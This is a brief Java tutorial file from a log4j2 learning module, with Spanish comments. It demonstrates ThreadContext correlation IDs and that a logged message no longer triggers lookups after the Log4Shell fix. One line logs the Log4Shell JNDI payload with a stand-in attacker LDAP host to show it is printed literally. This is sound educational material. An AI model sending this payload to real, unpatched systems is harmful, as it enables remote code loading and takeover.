package dev.raul.oskar.learning.java.logging.log4j2;

import org.apache.logging.log4j.LogManager;
import org.apache.logging.log4j.Logger;
import org.apache.logging.log4j.ThreadContext;

/** Recorrido del módulo {@code log4j2}: el ThreadContext y por qué un mensaje ya no ejecuta lookups (Log4Shell). */
public final class Main {

    private static final Logger LOG = LogManager.getLogger("tienda.pagos");

    private Main() {
    }

    public static void main(String[] args) {
        Memory memory = Memory.attach("tienda.pagos", "%-5level [%X{correlationId}] %msg");
        ThreadContext.put("correlationId", "req-42");
        try {
            LOG.info("pago aceptado: {}", "${jndi:ldap://atacante.example/x}"); // se registra tal cual
        } finally {
            ThreadContext.clearAll();
        }
        memory.lines.forEach(System.out::println);
    }
}
